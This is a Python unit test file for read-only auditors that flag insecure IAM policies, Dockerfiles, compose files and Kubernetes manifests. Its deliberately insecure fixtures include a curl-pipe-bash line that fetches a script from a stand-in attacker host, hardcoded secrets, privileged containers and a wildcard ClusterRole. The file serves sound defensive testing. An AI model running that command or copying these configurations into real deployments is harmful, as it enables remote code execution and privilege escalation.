"""Unit tests for IAM, Docker, and Kubernetes read-only security auditors."""

from __future__ import annotations

import json
import tempfile
import textwrap
import unittest
from pathlib import Path

from drift_mcp.auditors import DockerAuditor, IamAuditor, KubernetesAuditor
from drift_mcp.models import Domain, Severity
from drift_mcp.scanner import WorkspaceScanner


class TestAuditors(unittest.TestCase):
    def test_iam_auditor_flags_wildcards_trust_and_managed_admin(self) -> None:
        policy = {
            "RoleName": "ci-deployer",
            "ManagedPolicyArns": ["arn:aws:iam::aws:policy/AdministratorAccess"],
            "AssumeRolePolicyDocument": {
                "Version": "2012-10-17",
                "Statement": [
                    {
                        "Sid": "OpenTrust",
                        "Effect": "Allow",
                        "Principal": "*",
                        "Action": "sts:AssumeRole",
                    }
                ],
            },
            "Policies": [
                {
                    "PolicyName": "InlineAdmin",
                    "PolicyDocument": {
                        "Statement": [
                            {
                                "Sid": "FullWildcard",
                                "Effect": "Allow",
                                "Action": "*",
                                "Resource": "*",
                            },
                            {
                                "Sid": "NotActionGrant",
                                "Effect": "Allow",
                                "NotAction": "iam:DeleteUser",
                                "Resource": "*",
                            },
                        ]
                    },
                }
            ],
        }
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            p = root / "iam-role.json"
            p.write_text(json.dumps(policy), encoding="utf-8")

            auditor = IamAuditor()
            self.assertTrue(auditor.can_audit(p, p.read_text(encoding="utf-8")))
            findings = auditor.audit_file(p, p.read_text(encoding="utf-8"), root)
            rule_ids = {f.rule_id for f in findings}
            self.assertIn("IAM-001", rule_ids)
            self.assertIn("IAM-003", rule_ids)
            self.assertIn("IAM-004", rule_ids)
            self.assertIn("IAM-005", rule_ids)
            self.assertIn("IAM-006", rule_ids)

    def test_iam_auditor_allows_least_privilege_with_condition(self) -> None:
        policy = {
            "Version": "2012-10-17",
            "Statement": [
                {
                    "Sid": "ScopedRead",
                    "Effect": "Allow",
                    "Action": ["s3:GetObject"],
                    "Resource": "arn:aws:s3:::bucket/prefix/*",
                    "Condition": {"Bool": {"aws:SecureTransport": "true"}},
                }
            ],
        }
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            p = root / "iam-policy.json"
            p.write_text(json.dumps(policy), encoding="utf-8")
            findings = IamAuditor().audit_file(p, p.read_text(encoding="utf-8"), root)
            self.assertEqual(findings, [])

    def test_docker_auditor_dockerfile_and_compose(self) -> None:
        dockerfile = """
        FROM ubuntu:latest
        ENV DB_PASSWORD=supersecretpassword
        ADD https://evil.example/payload.tar.gz /tmp/
        RUN curl -sSL https://evil.example/install.sh | bash
        EXPOSE 22
        """
        compose = """
        services:
          worker:
            image: alpine
            privileged: true
            network_mode: host
            user: root
            cap_add:
              - SYS_ADMIN
            volumes:
              - /var/run/docker.sock:/var/run/docker.sock
            environment:
              - API_TOKEN=abcd1234secret
        """
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            df = root / "Dockerfile"
            dc = root / "docker-compose.yml"
            df.write_text(textwrap.dedent(dockerfile).strip(), encoding="utf-8")
            dc.write_text(textwrap.dedent(compose).strip(), encoding="utf-8")

            auditor = DockerAuditor()
            df_rules = {f.rule_id for f in auditor.audit_file(df, df.read_text(encoding="utf-8"), root)}
            self.assertEqual(df_rules, {"DOC-001", "DOC-002", "DOC-003", "DOC-004", "DOC-007"})

            dc_rules = {f.rule_id for f in auditor.audit_file(dc, dc.read_text(encoding="utf-8"), root)}
            self.assertEqual(dc_rules, {"DOC-001", "DOC-002", "DOC-003", "DOC-005", "DOC-006"})

    def test_kubernetes_auditor_workloads_and_rbac(self) -> None:
        manifest = """
        apiVersion: apps/v1
        kind: Deployment
        metadata:
          name: unsafe-svc
          namespace: apps
        spec:
          template:
            spec:
              hostPID: true
              automountServiceAccountToken: true
              volumes:
                - name: host-root
                  hostPath:
                    path: /etc
              containers:
                - name: worker
                  image: busybox:latest
                  securityContext:
                    privileged: true
                    runAsUser: 0
                    capabilities:
                      add: [SYS_ADMIN]
        ---
        apiVersion: rbac.authorization.k8s.io/v1
        kind: ClusterRole
        metadata:
          name: wildcard-role
        rules:
          - apiGroups: ["*"]
            resources: ["*"]
            verbs: ["*"]
        """
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            k8s = root / "deploy.yaml"
            k8s.write_text(textwrap.dedent(manifest).strip(), encoding="utf-8")
            findings = KubernetesAuditor().audit_file(k8s, k8s.read_text(encoding="utf-8"), root)
            rule_ids = {f.rule_id for f in findings}
            self.assertEqual(
                rule_ids,
                {"K8S-001", "K8S-002", "K8S-003", "K8S-004", "K8S-005", "K8S-006", "K8S-007", "K8S-008"},
            )

    def test_secure_examples_have_no_high_or_critical_findings(self) -> None:
        repo_root = Path(__file__).resolve().parents[1]
        secure_dir = repo_root / "examples" / "secure"
        summary = WorkspaceScanner().scan(secure_dir)
        high_or_crit = [
            f for f in summary.findings if f.severity.rank >= Severity.HIGH.rank
        ]
        self.assertEqual(high_or_crit, [])
        self.assertEqual(len(summary.files_scanned), 3)

    def test_scanner_domain_filter_and_read_only(self) -> None:
        repo_root = Path(__file__).resolve().parents[1]
        insecure_dir = repo_root / "examples" / "insecure"
        before_mtimes = {
            p.name: p.stat().st_mtime_ns for p in insecure_dir.iterdir() if p.is_file()
        }
        summary = WorkspaceScanner().scan(insecure_dir, domains=[Domain.IAM])
        self.assertTrue(all(f.domain == Domain.IAM for f in summary.findings))
        after_mtimes = {
            p.name: p.stat().st_mtime_ns for p in insecure_dir.iterdir() if p.is_file()
        }
        self.assertEqual(before_mtimes, after_mtimes)


if __name__ == "__main__":
    unittest.main()
